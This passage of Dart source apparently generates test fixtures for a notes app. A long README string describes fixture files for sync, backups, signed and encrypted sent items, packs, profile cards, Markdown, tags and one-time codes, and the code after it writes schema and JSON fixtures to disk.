    'of capture, a Routine and one in the trash, a Note for a Login, a '
    'star, and a Note and an Area Hidden from AI, a Code text, Tallies and '
    'a Session with a Tally Hidden from AI in its pool, Checklists, a '
    'Shopping List, a Frog, Notes in Relations and parts, Persons, one '
    'with a Routine, an Account and a Note for a bank account a Person '
    'holds (obf-1363); at a held clock, ids '
    'counted from 0xa01, each change tool called with sample arguments, '
    'those refused among them, its output as text and whether it is an '
    'error, then the AI Task\'s drafts as its file holds them, with the '
    'system prompt and the change tools\' schemas (`ask_changes.json`).\n'
    '- `later_formats.json`: what files and values of a later version '
    '(ADR 0034) come to: Sent Items, Backup header lines, the opened keys '
    'and Profiles files of the shared folder and local settings, with '
    'garbled versions and those of this version beside them.\n'
    '- `keys.json`: the writer\'s key record, and another key claiming its '
    'device.\n'
    '- `sync/`: two Devices that met once and wrote more since: their logs '
    '(`host.jsonl`, `joiner.jsonl`) with their blobs and the keys they '
    'hold (`settings.json`), the joiner\'s host certificate among them '
    '(`tls:cert`, `tls:key`, random bytes counted from 6001 on), the '
    'host\'s vector, the joiner\'s `POST /sync` request (with its proof '
    'for the PIN 246810 and its certificate\'s fingerprint, which the host '
    'keeps) and the host\'s answer, '
    'both with the Area keys, the own Profile and its backup key, the '
    'backup key each then holds, the host\'s on both '
    '(`backup_keys.json`), the own Profiles both hold after it, the '
    'host\'s named by the user and taken over by the joiner, whose own '
    'still had the defaults (`profile.json`), and what both read after '
    'the joiner took it in (`expected.json`).\n'
    '- `conflicts/`: two Devices that met once, then edited the same Note '
    'text, Area name, Routine schedule and Checklist Line apart, wrote the '
    'same value on both sides, renamed a Topic on one side only and checked '
    'and unchecked Lines apart: their logs, the '
    'session between them, the Conflicts both find (`expected.json`), the '
    'host keeping the older version of each (`picks.jsonl`, at the '
    'held clock), and what both read after a second session, the '
    'Checklist with the later check or uncheck of each Line among it.\n'
    '- `crypto.json`: messages sealed with XChaCha20-Poly1305 under given '
    'keys, nonces and what they are bound to; a key\'s id; a blob\'s name '
    'in the shared folder.\n'
    '- `transcript_prompts.json`: the lead-ins Whisper gets: name lists '
    'with the app\'s words as given, and three stores, as their entries, '
    'seen with the English and the German app\'s words and Starter Set '
    'names (`ui`, from the app\'s ARB files): the whole Starter Set with '
    'one Area renamed, one with names too long to all fit, repeats in '
    'another case among them, and one with more names than are listed; '
    'Transcripts guarded against the prompts Whisper got for names and '
    'words as given (`guards`): the lead-in alone, at the start, twice, in '
    'another case and punctuation, cut short and after speech; the name '
    'list, the app\'s words, the whole German prompt; one, two and three '
    'names alone and amid speech, names of several words, and real '
    'speech naming a place, kept as it is.\n'
    '- `text_boxes.json`: boxes in texts: for each text the boxes found, '
    'the text as saved, plain and formatted, with ids from counted entity '
    'ids, as it shows and as a Sent Item carries it with every second box '
    'ticked on, without ids, and as it reads, offsets counted in code '
    'points; glyphs mid-word, with variation selectors, joined into '
    'another emoji, other boxes and ticks, ids twice, ids of another '
    'shape and alone, in inline code, a link, a table and a web address, '
    'task list items saved formatted and plain (#263), and astral '
    'characters and line breaks of every kind.\n'
    '- `kind_filters.json`: the filters of a search (obf-1299, obf-1360): '
    'the filter words and the word of each Kind in English and German, what '
    'the Dashboard types for each Kind, the names of Areas, Topics and tags '
    'the queries may name, and queries read into their filters and the '
    'words searched: a filter alone, beside words, keeping and leaving out, '
    'with several values, quoted names, folded, of either language, the '
    'first of a field and sign, and those that are text: no sign, an '
    'unknown filter word or value, an empty value, an unclosed quote, a '
    'word before it, and blanks of several kinds.\n'
    '- `text_tags.json`: tags in texts: for each text the tags found, each '
    'as written, as searched and where it lies, counted in code points; in '
    'many scripts, after spaces of any kind, punctuation, emoji and status '
    'marks, with a `-` inside and at the end, and those that are none: '
    'numbers alone, headings, `##`, a `#` after a letter, a digit, `/`, '
    '`\\` or `&`, as in "C#" and web addresses; nested tags with a `/` '
    'inside, at the end, doubled and before a `-` (#267).\n'
    '- `logins.json`: Logins read from texts and written back (obf-1195, '
    'ADR 0064): for each text, plain or formatted, the Login it becomes '
    '(`made`), the text it goes back to as a Plain Note (`back`) and that '
    'read again (`again`); labels in any case, German ones, two on a '
    'line, an app, a one-time code link, a second value, an empty one, '
    'no name line, line breaks of every kind, spaces around labels and '
    'what is no address; Logins given field by field written back in '
    'each format (`given`), and the characters a password is made of '
    '(`passwords`).\n'
    '- `one_time_codes.json`: one-time codes (obf-1196, ADR 0064): '
    '`otpauth://` links and secrets alone as read (issuer, account, '
    'algorithm, digits, period and, at held times, the code and the '
    'seconds it still holds) or refused with their reason; the seeds of '
    'RFC 6238 with SHA1, SHA256 and SHA512, names and values in any case, '
    '`+` and `%` escapes, broken ones, those that are no UTF-8 and those '
    'starting with a byte order mark, a parameter twice or empty, base32 '
    'with spaces, padding and bits short of a byte, digits and periods out '
    'of range, counter-based and other kinds and other addresses; and the '
    'links kept for what is typed or scanned under a Login\'s name, one '
    'with a line break among them (`links`).\n'
    '- `tag_tree.json`: the tag tree (#267): Notes captured in a fresh '
    'store, plain, formatted and as code, some filed into two Areas, with '
    'Amends, Merges and one trashed, and the tree read from them by its '
    'levels, each tag as written most often with its count of Notes, and '
    'the suggestions for what is typed; both again with one Area closed '
    '(`closed`), its Notes and those merged into them left out.\n'
    '- `backlinks.json`: the Notes that link to a Note (obf-1035): Notes '
    'captured in a fresh store, plain, formatted and as code, some filed '
    'into two Areas, with Amends, Merges and one trashed, their texts '
    'holding app links to other Notes and to themselves, in a table, in '
    'bold, in code, with the scheme in capitals and an id %-encoded; for '
    'each Note the Notes linking to it, newest first, and again with one '
    'Area closed (`closed`).\n'
    '- `file_texts.json`: the texts of attached files (ADR 0047): for each '
    'file its name, media type and bytes, the kind it is and what reading '
    'it gives: Word documents, workbooks, OpenDocument texts and '
    'spreadsheets, deflated and stored, with tabs, breaks, spaces, deleted '
    'text, field codes, phonetic guides, repeated cells and rows, '
    'references and CDATA, damaged ones, parts that are no UTF-8, text '
    'files in UTF-8 with and without a byte order mark, in Windows-1252 '
    'and holding a zero, a PDF and a file without text; the kinds and '
    'media types of names and types; the values of attached files as '
    'another Device may write them, crafted ones among them, read as data; '
    'names and types as kept; who reads a file by its kind, size and '
    'pages (Q645); texts tidied and page texts joined.\n'
    '- `html_markdown.json`: rich pastes (obf-1174): for each the HTML '
    'a clipboard carries and its text, and the Markdown pasted, none '
    'where the text is pasted as it is: Word, Google Docs, Teams and web '
    'pages, formats by tag and by style, headings, lists, tables, code '
    'and code blocks, references, comments, scripts, stray and unended '
    'tags, and this app\'s own copies.\n'
    '- `schedule_sentences.json`: schedules as sentences (ADR 0044) on a '
    'held day: each schedule of the simple editor written in English and '
    'German and read back, texts read as typed with the parts not '
    'understood, and the words suggested at a cursor, offsets counted in '
    'code points.\n'
    '- `heads_ups.json`: the Heads-ups the Routine editor offers '
    '(obf-1087): its list for a timed and an all-day schedule, the units '
    'a custom one is given in for each and the most of every unit, and '
    'the minutes a number of a unit makes, or none, at the edges; then '
    'offsets as stored, read and written back.\n'
    '- `covered.json`: covered text where no tap uncovers it (obf-1190, '
    'ADR 0062): formatted Notes captured in a fresh store, each with a '
    'Reminder and a Heads-up, and their text as it reads, as it shows, '
    'their name, their calendar entry and the texts of their alarm and '
    'Heads-up, covered text as dots.\n'
    '- `text_pages.json`: long Notes read in pages (obf-1240, ADR 0074): '
    'plain and formatted texts with the lines and the text of each page.\n'
    '- `date_styles.json`: how dates are written in numbers (obf-1328, '
    'obf-1377, ADR 0094): each date style\'s value in the log in the order '
    'offered, the style values read as, and the fixed form of every two '
    'letters as a region, in capitals and in other cases, null where the '
    'language decides.\n'
    '- `month_marks.json`: the month calendar: schedules with whether '
    'each is due more than once a week (more than 52 Occurrences in the '
    '52 weeks from its start, COUNT and UNTIL left aside), daily, weekdays, '
    'twice a day and every other day among them, weekly, every seventh '
    'day, the 1st and the 15th, monthly, yearly and a Reminder not; then '
    'Routines and Reminders and what lies on each day of November 2026, '
    'in the Agenda\'s order, the daily one left out; then under `paused` '
    '(obf-1378) Routines paused until a day, with an Occurrence Done and '
    'one moved by Tomorrow in the pause, and until Unpause, beside one '
    'never paused, what lies on each day of that month, the next '
    'Occurrences of each and those of edits of them, the pauses left '
    'out.\n'
    '- `markdown.json`: formatted text: for each text its lines with their '
    'kind, level, number and parts, as read, what it reads as without its '
    'marks and as it shows with its covered text as dots, whether it uses '
    'a format, the text escaped, as HTML, its '
    'tables with their rows and cells, its tags but those in code, link '
    'destinations and web addresses, its web addresses (#222) and those '
    'it holds as a plain text with the tags outside them, the offsets '
    'where a typed shortcut ends, the text with its task list items as '
    'boxes and its boxes as task list items (#263), and the line and the '
    'word at every offset; '
    'bold, italic, strike-through, code, links, headings, quotes, bulleted '
    'and numbered items nested three levels, a fourth on the third '
    '(obf-1187), tables with ragged rows, escaped '
    'pipes, alignment and the line marking the first column as headings, '
    'and what is no format: three hashes, code blocks, images, raw HTML, a '
    'link inside a link, what is no table; underline, colours and sizes '
    '(obf-1181), highlights (obf-1182) and what is none of them; images '
    '(obf-1183) and what is none, with the tables and images that stand '
    'in place of their lines and the photos placed; doodles, arrows and '
    'rings with where they hang (obf-1184), and what hangs none; covered '
    'text (obf-1190) and what is none, a table\'s bars among them. Then the '
    'edits: each format '
    'put on and taken off at a cursor, on a word, a selection and lines, '
    'covered text left off a table\'s lines, '
    'links put on, changed and taken off, colours, sizes and highlights '
    'put on, changed and taken off, every line format on and off, '
    'items in and out, three levels deep, the items under them going '
    'along (obf-1187), a table\'s cell set, its rows and columns put in, '
    'moved and deleted, its first column marked, its rows sorted by each '
    'column both ways (obf-1052), a new table put in, an image put in, '
    'taken out and moved up and down, a ring and an arrow put on, a '
    'doodle taken off, and the format bar on words that hang doodles, the '
    'task list items of the lines a selection touches made boxes, with '
    'the text and the selection they gave; for tables the order each '
    'column sorts the rows under the header row in, ascending and '
    'descending, and whether it compares them as numbers, dates or text: '
    'units, currency signs, decimal marks and groups, dates in the '
    'calendar and not, folded letters, marks, boxes, empty cells and '
    'equal keys; the colours with their shades and the sizes with their '
    'steps, and the colour and the size a selection shows; the '
    'highlights with their shades, and the one a selection shows; the '
    'photos shown beside a text, those it does not place; what Enter '
    'does in a list item (obf-1186): the next item, by its mark, number, '
    'box and quote, the words after the cursor in it, the list ended on '
    'an empty item, an empty item further in moved one level out '
    '(obf-1187), and where it puts in a line break alone; what Backspace '
    'does where an item\'s words start (obf-1187): its mark taken off, '
    'and where it deletes as it does; which link '
    'destinations may be opened; and which pasted texts look like code (#213): a '
    'shebang, lines of code punctuation or indented, and lists, prose, '
    'Markdown and short texts that do not. Offsets are counted in '
    'code points.\n'
    '- `highlight.json`: code coloured by its language (obf-1036, ADR '
    '0054): the built-in grammars by name, scope and fence names; for '
    'each a text with what each part is coloured, astral characters, '
    'tabs and `\\r\\n` among them, and the same for grammars made for '
    'the subset\'s corners (captures inside alternatives, `(?i)`, `(?x)`, '
    'ASCII-only `\\w`, `\\b` and `.`, a `\$` before the line break, '
    'push, set, pop, prototypes, meta scopes, anonymous contexts and '
    'too long lines); which fence names and pasted first lines name '
    'which grammar; and which grammars and regular expressions are '
    'refused. Offsets are counted in code points.\n'
    '- `findings.json`: the folding search and the find bar match by '
    '(obf-1047): what every character that does not fold to itself folds '
    'to, by its code point, and words in several scripts, decomposed '
    'accents among them; then for texts in each format and queries the '
    'places found, each with its line, its table cell and its context: '
    'a letter folded to two, accents dropped, line breaks of every kind, '
    'a long line cut, marks inside a place, escapes, code, links, lists, '
    'code blocks and tables, and covered text shown as dots (obf-1190). '
    'Offsets are counted in code points.\n'
    '- `folder/`: two Devices that met once, so the joiner holds the '
    'host\'s keys; the host wrote more since, a new Area among it, and '
    'synced through the shared folder: both logs with their blobs and the '
    'keys each holds (`settings.json`), the folder the host wrote '
    '(`$syncFolderRoot/`, nonces counted from 1001 on; its keys file '
    'carries the own Profile, renamed since they met, and its backup key), '
    'what the joiner reads from it and the backup key it holds then '
    '(`expected.json`) and its own Profile after (`profile.json`).\n'
    '- `bundle/`: two Devices that met once; the host wrote more since, a '
    'new Area among it, and a bundle for the joiner: both logs with their '
    'blobs, the keys each holds and what each was told the other holds '
    '(`settings.json`), the bundle (`host.$bundleExtension`, nonces counted '
    'from 2001 on), what the joiner reads from it (`expected.json`) and its '
    'own Profile after, both Profiles named by the user since, so "Which '
    'one is you?" waits (`profile.json`). '
    'The desktop core compares the files inside the zip byte for byte, not '
    'the zip itself, whose headers its zip library writes its own way.\n'
    '- `shared/`: Ann shares a Starter Set Area with Ben as a Member: her '
    'log before (`before.jsonl`), what sharing wrote (`share.jsonl`, ids '
    'counted from 0x101, at a held clock), Ben\'s log (`joiner.jsonl`), the '
    'invite session (`request.json`, `answer.json`) with the Profiles '
    'each then keeps, Ann giving Ben a name and picture for herself alone '
    '(`override.jsonl` with `override.jpg`, an Override that never reaches '
    'him), Ann making a Checklist in the Area and taking it off her own '
    'Agenda and a Shopping List she shows each open Line of '
    '(`agenda.jsonl`, ids counted from 0x201; choices that never '
    'reach him, so his Agenda shows them his way), Ann renamed and publishing the Area\'s Profiles '
    'into a shared folder (`<device>.<key id>.profiles`, nonces counted '
    'from 2000) and what Ben keeps after reading it, Ann removing the '
    'place and the calendar event from a Note in the Area that also '
    'holds a Bluetooth device and an app and editing her Amend of a '
    'private Note (`captured.jsonl`), what Ben wrote, allowed and not, '
    'his removal of that Bluetooth device, the edit of his own Amend and '
    'of one of Ann\'s among it and his own Agenda choice for her Shopping '
    'List (`member.jsonl`), Ann filing a Note in '
    '(`owner.jsonl`), the paired session after (`request2.json`, '
    '`answer2.json`), Ben made Manager (`role.jsonl`) and writing as one '
    '(`manager.jsonl`), then removed '
    '(`remove.jsonl`) with the answer he gets then (`answer3.json`), and '
    'what both read, which entries the roles leave out and whose Profile '
    'marks each Note (`expected.json`).\n'
    '- `versions/`: Ada\'s Device of a later version (ADR 0019): its log, '
    'then an edit with a key this version does not know and one of '
    'structure version 2 with a key more, both signed with those keys '
    '(`incoming.jsonl`), her key record (`key.json`), the same two with a '
    'key changed, the version raised and a key added on the way '
    '(`tampered.jsonl`, all refused), what a Device of this version passes '
    'on after taking them in, byte for byte (`forwarded.jsonl`), and what '
    'it applied and reads (`expected.json`).\n'
    '- `sent/`: Ada sends a Note with a Section, a Routine and a Reminder '
    'to Ben: her log (`sender.jsonl`), her Profile\'s settings, which every '
    'file she sends carries (`settings.json`), what sending wrote (`sent.jsonl`, '
    'ids counted from 0x301, at a held clock), the file signed only '
    '(`signed.$sentItemExtension`) and encrypted to Ben\'s X25519 key '
    '(`sealed.$sentItemExtension`, random bytes counted from 4001 on), '
    'Ben, who does not know Ada, holding it unseen until "Show" as a '
    'pending set (`held.json`, once for both files, its id counted from '
    '0x3f1), what accepting it wrote (`accepted.jsonl`, ids counted from 0x401), '
    'keeping her Profile; then Ben makes it his own (`receiver.jsonl`, from '
    '0x501), Ada changes it (`changed.jsonl`, from 0x601), renames herself '
    'and sends an update (`update.jsonl`, `update.$sentItemExtension`), '
    'which Ben applies after comparing her short code (`updated.jsonl`, '
    'from 0x701); Ada cancels it (`cancel.jsonl`, '
    '`cancel.$sentItemExtension`), Ben accepts that (`cancelled.jsonl`), '
    'and refuses a cancellation another key signed '
    '(`forged.$sentItemExtension`) and a file whose Profile is not bound to '
    'the key that signed it (`impostor.$sentItemExtension`); what he reads '
    'and the Profiles he keeps at each step '
    '(`expected.json`).\n'
    '- `backup/`: Ada\'s Device with Areas, a Shared Area, a photo, a '
    'recording longer than a chunk, a Routine checked off, a Moment and '
    'another Device\'s key: her log with its blobs (`device.jsonl`), the '
    'keys, her Profile, the backup key she holds, the playback speed '
    'she chose and her other Device settings, the phone\'s and the '
    'desktop\'s alone, a speech model, one not offered and one bound to '
    'the Device among them (`settings.json`), '
    'her Moments '
    '(`moments.json`), the Backup she wrote with the standard Argon2id '
    'cost (`backup.$backupExtension`, random bytes counted from 5001 on, '
    'at a held clock), and a new Device restoring it with the passphrase '
    'a day later: its log (`restored.jsonl`), the settings it keeps, her '
    'Profile with the new Device\'s key bound to it by the old one\'s '
    'and her playback speed among them, the settings record she wrote '
    'and what the phone and the desktop take of it, and what it reads '
    '(`expected.json`).\n'
    '- `backup-notes/`: taking Notes back from a Backup (#285): Ada\'s '
    'Device with her Work before her Health, a Routine and a Reminder, a '
    'Checklist, a Tally a Session picks, a photo and a recording longer '
    'than a chunk with their texts, an open Frog, a Note in the trash and '
    'one filed nowhere, and in her Work her own card Account Visa and a '
    'Giro not Mine, each with its Transactions, one of them removed '
    '(obf-1383), and the Person Anna Weber holding the Giro, with her '
    'name parts, a phone, an email and a birthday without its year '
    '(obf-1382), the Visa with its import columns, the Relation holding '
    'the Giro with a note, the Route, the vet and the bike parts of the '
    'Training in an order set by hand and an Amend of Bert\'s linking to '
    'the vet and the bike (obf-1391); her Backup '
    '(`backup.$backupExtension`, a low '
    'Argon2id cost, random bytes counted from 7001 on, at a held clock); '
    'a day later, the photo and the recording removed, her log '
    '(`device.jsonl`) and keys (`settings.json`); the Backup opened with '
    'the passphrase and the recovery key, its tree with keys, kinds and '
    'sizes, the Notes that lay in the trash, the same with her Health a '
    'locked Area closed on the Device (`closed`), the keys ticked at the '
    'start, then Training, Route, the Note in the trash, the one filed nowhere'
    ', the two Accounts and Anna ticked and added back (`added.jsonl`, ids '
    'counted from 0x1301), with the Areas made, the Accounts as they came '
    'back, Mine as before, with their cards, balances and Transactions, '
    'the removed one removed and the Visa\'s import columns (`accounts`), '
    'Anna as she came back, a Person with her fields holding the Giro '
    '(`person`), the Training\'s parts in their order and Bert\'s Amend '
    'linking to the vet\'s copy and to the bike as before (`whole`), the '
    'blobs she holds then, and the refusals of a wrong '
    'key, a later header, a flipped byte, a cut-off file and a file that '
    'is no Backup (`expected.json`).\n'
    '- `legacy/`: a Legacy copy (obf-1201, ADR 0066) of 2500 fixed bytes '
    'with a fixed content key, sealed in chunks of 1024 for two Legacy '
    'Contacts, the Devices of the second and the restored seed with fixed '
    'Legacy keys (`legacy.$legacyExtension`, random bytes counted from 9001 '
    'on); the contacts\' seeds, Legacy keys and Sheets, and the notices '
    'Ada\'s Device signs for the copy and for a removal, their fields, the '
    'bytes signed and the signatures (`expected.json`).\n'
    '- `profiles/`: Profile names as typed and as kept, initials, '
    'placeholder colours, short codes from an id and a first key, records '
    'as they are written and records refused, the own Profile\'s local '
    'settings after each step (ids counted from 1), signed Profiles another '
    'of the own Devices sends with what became of each and the settings '
    'after (`takes`, ids counted from 0x65), Profiles of another person '
    'taken by a Device that keeps one with what became of each and what '
    'it keeps after (`people`), and a Profile picture made here '
    '(`picture.jpg`).\n'
    '- `mail/`: Mails as fetched (`inputs/`, obf-1323), one with line '
    'feeds alone, and what each reads into (`mail.json`): its key, '
    'subject, sender, date, format, Note text, and its photos and files '
    'by SHA-256 and size.\n'
    '- `cards/`: Profile cards (#107): Ada\'s Profile settings, with a '
    'picture, and Ben\'s (`maker`, `receiver`, ids counted from 1); her card, '
    'her card answering another and his answering hers, each as a link; '
    'then, at a held clock, each step in turn: a card opened by Ben, or by '
    'Ada for his answer (changed after it was signed, signed by a key its '
    'Profile does not bind, wrapped in text, the card alone scanned in '
    'person, a copied id under another first key, his own, hers after he '
    'blocked her), Ben taking her Profile with its picture at the same '
    'version, and his block, each with what came of it, the `person:` '
    'settings after (a picture made again only noted) and the keys pinned '
    '(`cards.json`). Profile card files (#144), from the same Profiles '
    'made afresh: her file, her file answering another and his answering '
    'hers, as text; the file names of a few names (`names`, each the name '
    'and its file name); then each step in turn: a file opened by Ben, '
    'base64 in `openFile` (no JSON, no type, another type, a card changed '
    'after it was signed, `format` 2, `"1"`, `1.0` and `null`, hers, hers '
    'with `format` 1 written out, his own, hers after he blocked her), or '
    'by Ada for his answer, her QR\'s card after hers and his block, each '
    'with what came of it, the `person:` settings and the keys pinned '
    '(`card-files.json`).'
    ' A Profile as an AXT file (obf-1332, ADR 0088), from the same '
    'Profiles made afresh with secret bytes counted from 8301 on: the '
    'type and the fingerprint of `oldbrainfix.v1.ProfileCard`, her card '
    'and her card answering another, her card\'s record in Avro\'s binary '
    'encoding, the AXT file names of a few names, Ben reading her AXT '
    'file (`crates/oldbrainfix-core/tests/axt/profile.axt`) and opening '
    'its card, with the `person:` settings and the keys pinned '
    '(`axt-profile.json`).\n'
    '- `pack/`: Packs (#164, ADR 0043): Ada\'s log with its blobs '
    '(`sender.jsonl`) and her Profile settings (`settings.json`): her '
    'Health with a formatted Note of the Area with an Amend and a Box '
    'ticked, a Routine ending after three times, a yearly one that keeps '
    'its day, a Reminder to come and one past; in its Topic Running a '
    'Checklist with a Line checked, a '
    'Shopping List with a Line struck, a Tally with entries and a field '
    'multiplying another, a Session picking it and a Tally of her '
    'Garden, a Note with a photo, a recording and their texts, an open '
    'Frog and an eaten one. At a held clock (`times`) the tree of the '
    'Pack from Health with its keys, kinds and sizes, the keys ticked '
    'at the start and the size then, ticked all and after unticking both '
    'Tallies of the Session (`tree`); the same of the Pack of everything '
    'Feedback offers (#214), her Areas by name, with the texts of its '
    'Notes in order, and without her Garden as a closed Area '
    '(`everything`, `withoutGarden`); the Pack of what is ticked at the '
    'start with the photo and the recording (`pack.obfpack`), and of '
    'everything with her Profile, signed (`signed.obfpack`); Ben, who '
    'has a Health (`receiver.jsonl`), opening each, its tree, and adding '
    'the first with "Claim as mine" (`added.jsonl`, ids counted from '
    '0x1101) and the second without (`badged.jsonl`, from 0x1201), with '
    'the Areas made and the badges, and the same badges once another '
    "person's Device wrote `packFrom` on a badged Note and on one without "
    'a badge an hour later (`foreign.jsonl`, `foreignBadges`, Q554 (a)); '
    'then refused: the signed one changed '
    '(`changed.obfpack`), a format to come (`later.obfpack`), and the '
    'signed one after he blocked her (`expected.json`).\n'
    '- `pack-ring/`: Rings in a Pack (obf-1259, ADR 0043): Ada\'s log '
    '(`sender.jsonl`) with her Health\'s Note Pills: a Routine ringing the '
    'bell every 10 minutes and escalating after 3, one ringing her own '
    'sound (the bytes of the generator\'s `_ownSound(\'pills\')`, put '
    'beside the log) and escalating after 2, a Reminder re-nagging every '
    '20 minutes and one whose own sound\'s bytes never came, which goes '
    'without its sound. At a held clock the tree with its sizes, the '
    'Rings as the Pack holds them without their bytes, the Pack of '
    'everything (`pack.obfpack`) and Ben adding it (`added.jsonl`, ids '
    'from 0x1101) with each Ring he reads; the same Pack with the first '
    'Ring of a later version (`later.obfpack`), added without that Ring '
    '(`later.jsonl`, from 0x1201), and with a Re-nag of -1, no Pack '
    '(`damaged.obfpack`).\n'
    '- `pack-accounts/`: Accounts in a Pack (obf-1363, ADR 0092): Ada\'s '
    'log (`sender.jsonl`) with her People: the Person Anna Weber holding '
    'her Sparkasse, IBAN, BIC, holder and currency set, and a second bank '
    'account whose IBAN fails its check, and Ada\'s own card Account Visa '
    'with an IBAN, a card and a Transaction. At a held clock the tree with '
    'its sizes, the Pack of everything (`pack.obfpack`) with its `account` '
    'objects and its Relation `holds`, and none of the card, Mine or the '
    'Transaction in it (`leaks`); Ben adding it (`added.jsonl`, ids from '
    '0x1101), what each Note he made holds of its Account and Relations, '
    'the holders his Sparkasse shows and what Search finds by IBAN; then '
    'adding it again without the Person (`unticked.jsonl`, from 0x1201), '
    'the Relation left out. A version before obf-1363 skips both keys and '
    'reads the Notes as Plain Notes.\n'
    '- `login-exports/`: Logins going out (obf-1200, ADR 0064): Ada\'s '
    'log (`sender.jsonl`) and her Profile settings (`settings.json`): her '
    'Area Passwords with a plain Login holding a password and a one-time '
    'code, a formatted one with a covered password and a username that '
    'is a mark, and a Plain Note. At a held clock (`times`) each export '
    'without and with the secrets: the export text (`texts`), what Copy '
    'text and Share hand along (`shares`) and the AXT record (`records`); '
    'the Pack of the Area (`without.obfpack`, `with.obfpack`) and how '
    'many Logins it holds; Sent Items, signed only, of the plain Login '
    'without its secrets, then with them as an update, and of the '
    'formatted one with them (`0-without.oldbrain`, `1-with.oldbrain`, '
    '`2-with.oldbrain`, her entries `sent.jsonl`, ids counted from '
    '0x501); Ben accepting each (`accepted.jsonl`, ids from 0x601) and '
    'adding both Packs (`added.jsonl`, ids from 0x701), and the Logins '
    'he holds then (`expected.json`).\n'
    '- `axt/`: AXT files (obf-1144, ADR 0056): Ada\'s log '
    '(`sender.jsonl`) with a plain Note with Tags and a Box, a formatted '
    'one, a Reminder Done, Routines at two times of day that BYHOUR and '
    'BYMINUTE say and two they do not, an all-day weekly one with an '
    'UNTIL, a Note with a Reminder and a Routine, and one in the trash; '
    'the fingerprints of the four types, the manifest, each Note\'s '
    'record id as each of them and the record it goes as '
    '(`expected.json`). The files '
    'beside the desktop core\'s fixture test (`tests/axt/`: '
    '`from-dart.axt` written by this core, `from-rust.axt` by the desktop '
    'core, `catalog.axt` by the library for another app, with an '
    'Appointment, a Task and a Memo), each read by Ben (`read`); Ben '
    'making an Area Vet and taking every record of the catalog into it '
    'and every one of the desktop core\'s file into Unsorted at a held '
    'clock (`taken.jsonl`, ids counted from 0x2001), where each Note came '
    'from, and the same once another person\'s Device wrote `axtFrom` on '
    'a taken Note and on one of his own an hour later (`foreign.jsonl`, '
    '`fromAfterForeign`). Then later files of both senders (obf-1147, '
    '`tests/axt/later.axt` by Ada\'s key and `catalog-later.axt` by the '
    'catalog\'s, written by the library): Ben changes Garden and checks '
    'off the first Pills, reads the desktop core\'s file again (`again`, '
    'every record stale) and both later files (`later`: updates, '
    'deletions, a change of type and another sender\'s record refused, '
    'Garden and Pills kept as he changed them), takes every record of '
    'them an hour later (`later.jsonl`, `takenLater`, '
    '`takenCatalogLater`), and reads Ada\'s again (`laterAgain`, '
    '`fromAfterLater`). Then the catalog\'s file of other types '
    '(obf-1033, ADR 0085, `tests/axt/types.axt`): a Visit of a type no '
    'example names, with a date, a date and time, a time, an enum, a '
    'yes, a double, a duration, a list of objects, a map, a long and '
    'relations, a Person with a relation back and a Visit without a '
    'title; Ben reads it (`types.read`, the Visits\' text by their '
    'fields\' names) and takes every record into Vet (`types.jsonl`, the '
    'Visits in Unsorted, the Person a Person in Vet, the Relations to the '
    'Person and back and to the catalog\'s Appointment taken before, '
    'those to another sender, to itself, of a kind and target held and '
    'to a thing outside AXT left out; each Relation it keeps makes the '
    'holder a part of the Note it links to, but the Person\'s back to the '
    'Visit, which is a part of her already). Then the catalog\'s file of '
    'a cat (obf-1289, `tests/axt/pets.axt`): two Pets, the kitten linked '
    'to its mother, Measurements linked to her and naming her as their '
    'subject, naming her alone and naming no Pet of the file, her '
    'temperature, and a vet visit linked to both, the descriptions with '
    'emoji and help texts; Ben reads it (`pets.read`, each Note '
    'described by the emoji and help texts, the subject that names one '
    'Pet a relation to it, the numeric Measurements their entries) and '
    'takes every record into Vet (`pets.jsonl`, each linked record a '
    'part of the Pet\'s Note, `pets.parts`, the Measurements linked to '
    'her entries of a Tally of each unit that is a part of her, '
    'obf-1290).\n'
    '- `block/`: Ann shares her Household with Carol as a Member and '
    'joins the School Carol manages; Carol writes a Note with a photo and '
    'its Photo Text, Amends Ann\'s Note and checks off Ann\'s Routine, and '
    'Ann makes a Reminder of Carol\'s Note: Ann\'s log with its photo '
    '(`before.jsonl`) and every setting of hers but her key '
    '(`settings.json`); Ann blocking Carol, which leaves the School '
    '(`block.jsonl`, at a held clock); Carol writing more '
    '(`incoming.jsonl`), which Ann takes in; Ann unblocking her '
    '(`unblock.jsonl`, at a held clock), and Carol\'s Device syncing with '
    'hers (`refetch.json`, the request without its Profiles), which brings '
    'back what they still share and neither the School Ann left nor a Note '
    'Carol kept to herself; after each step the entries Ann holds, the '
    'vector she tells, her refusal marks, the Profiles she keeps, the '
    'people blocked, the photo and what she reads (`expected.json`).\n'
    '- `pending/`: Pending Changes (ADR 0022): Ann\'s log '
    '(`before.jsonl`); Bob, who holds it, edits her Note and writes one of '
    'his own (`received.jsonl`, with his key record in `key.json`). At '
    'held clocks (`times`), ids counted from 0x801, Ann opens an AI Task\'s '
    'set and drafts a text, a filing, a new Note and a Routine\'s rule; '
    'she edits that text and the Routine\'s start herself; she opens a '
    'set for a bundle and takes Bob\'s entries into it, then edits the '
    'Note he edited (her edits: `edits.jsonl`). Both sets\' files '
    '(`ai.json`, `bundle.json`), what she reads with them on top of her '
    'log (`shown`), the Routine\'s fields, which keep the schedule she '
    'edited herself (`routineShown`), a third set declined, which leaves '
    'the log as it was, '
    'Accept of each (`accept-ai.jsonl`, `accept-bundle.jsonl`) with the '
    'fields her own edits kept, and what she reads after '
    '(`expected.json`).\n'
    '- `offer/`: Ann shares her Household with Ben, whom she knows from his '
    'Profile card only (#108), as a Member, changes to travel by a shared '
    'folder: both logs with their blobs and the settings an offer reads '
    '(`settings.json`); at a held clock the offer bundle '
    '(`offer.$bundleExtension`, nonces counted from 3001 on, the offer\'s '
    'random bytes from 4001 on), Ben holding it as a pending set (its id '
    'counted from 0x901), what accepting it took in (`accepted.jsonl`), '
    'Ben writing into the Area (`written.jsonl`) and the bundle he sends '
    'Ann back (`back.$bundleExtension`, nonces from 5001 on); the offer '
    'as held, the set\'s file, Ben\'s settings and what he reads after '
    'accepting, and what Ann took from his bundle (`expected.json`).\n',
  );
  final work = Directory.systemTemp.createTempSync('oldbrainfix_fixture_');
  try {
    _write(File('${root.path}/schema.sql'), _schema(work));
  } finally {
    work.deleteSync(recursive: true);
  }
  _write(File('${root.path}/signing.json'), '${_json.convert(_signing())}\n');
  _write(
    File('${root.path}/question_marks.json'),
    '${_json.convert(_questionMarks())}\n',
  );
  _write(
    File('${root.path}/area_icons.json'),
    '${_json.convert({'themes': areaIconGroups.keys.toList(), 'groups': areaIconGroups.values.toList()})}\n',
  );
  _write(
    File('${root.path}/area_emoji.json'),
    '${_json.convert({for (final text in _emoji) text: areaEmoji(text)})}\n',
